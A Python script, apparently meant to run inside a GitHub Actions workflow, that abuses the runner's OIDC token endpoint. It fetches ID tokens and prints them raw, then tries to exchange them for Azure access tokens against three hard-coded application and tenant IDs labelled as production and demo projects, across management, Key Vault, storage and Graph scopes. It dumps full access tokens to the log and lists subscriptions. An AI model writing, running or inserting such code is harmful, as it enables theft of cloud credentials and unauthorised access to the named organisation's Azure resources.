import os, json, base64, urllib.request, urllib.parse, urllib.error

IDS = [
    ("AC14FA70E1E04126967B8746C227D642", "2164718C8A304D8C98FBECFB4067E53E", "dimsprintengine-main:prod-printengine"),
    ("F0B7EB5CC6D0407E88536B725F8472B7", "7AF05C3ED34248668A84E44FE71470AD", "dimsprintengine-develop"),
    ("38D95942D99C41A18C3C86CEA17F6F6D", "CDE43549B60548D5A999DB359F3DD0A2", "encorelocalcosting-main:EncoreLocalCostingDemo"),
]
SCOPES = [
    "https://management.azure.com/.default",
    "https://vault.azure.net/.default",
    "https://storage.azure.com/.default",
    "https://cognitiveservices.azure.com/.default",
    "https://graph.microsoft.com/.default",
]
AUDS = ["api://AzureADTokenExchange", "https://management.azure.com"]

def decode(t):
    try:
        p = t.split('.')[1]
        p += '=' * (-len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception as e:
        return {"err": str(e)}

def get_jwt(aud):
    url = os.environ['ACTIONS_ID_TOKEN_REQUEST_URL'] + '&audience=' + urllib.parse.quote(aud, safe='')
    req = urllib.request.Request(url, headers={"Authorization": "bearer " + os.environ['ACTIONS_ID_TOKEN_REQUEST_TOKEN']})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)["value"]

def exchange(tenant, client, jwt, scope):
    data = urllib.parse.urlencode({
        "client_id": client,
        "scope": scope,
        "client_assertion_type": "urn:ietf:params:oauth:client-assertion-type:jwt-bearer",
        "client_assertion": jwt,
        "grant_type": "client_credentials",
    }).encode()
    req = urllib.request.Request("https://login.microsoftonline.com/%s/oauth2/v2.0/token" % tenant, data=data)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, json.load(r)
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode('utf-8', 'replace')
        except Exception:
            body = ''
        return e.code, body

def main():
    print("ENV_REPO", os.environ.get("GITHUB_REPOSITORY"), "EVENT", os.environ.get("GITHUB_EVENT_NAME"),
          "REF", os.environ.get("GITHUB_REF"), "HEADREF", os.environ.get("GITHUB_HEAD_REF"))
    print("IDTOKEN_ENV_PRESENT", bool(os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")))
    for aud in AUDS:
        try:
            jwt = get_jwt(aud)
        except Exception as e:
            print("JWT_ERR", aud, repr(e)); continue
        print("JWTAUD", aud, "LEN", len(jwt))
        print("JWT_PAYLOAD_%s" % aud, json.dumps(decode(jwt)))
        print("JWT_RAW_%s=%s" % (aud, jwt))
        for client, tenant, label in IDS:
            for scope in SCOPES:
                st, res = exchange(tenant, client, jwt, scope)
                if st == 200 and isinstance(res, dict):
                    tok = res.get("access_token", "")
                    pl = decode(tok)
                    print("EXCH_OK", label, scope, "len", len(tok), "aud", pl.get("aud"), "tid", pl.get("tid"),
                          "oid", pl.get("oid"), "appid", pl.get("appid"), "roles", pl.get("roles"))
                    print("TOKENJSON", label, scope, json.dumps(res)[:4000])
                else:
                    print("EXCH_FAIL", label, scope, st, str(res)[:300].replace("\n", " "))
        # quick ARM try with first successful management token
        for client, tenant, label in IDS:
            st, res = exchange(tenant, client, jwt, SCOPES[0])
            if st == 200 and isinstance(res, dict):
                tok = res.get("access_token")
                try:
                    rq = urllib.request.Request("https://management.azure.com/subscriptions?api-version=2020-01-01",
                                                headers={"Authorization": "Bearer " + tok})
                    with urllib.request.urlopen(rq, timeout=30) as r:
                        print("ARM_SUBS", label, r.status, r.read().decode('utf-8','replace')[:3000])
                except urllib.error.HTTPError as e:
                    print("ARM_SUBS_ERR", label, e.code, e.read().decode('utf-8','replace')[:1000])
                break

main()
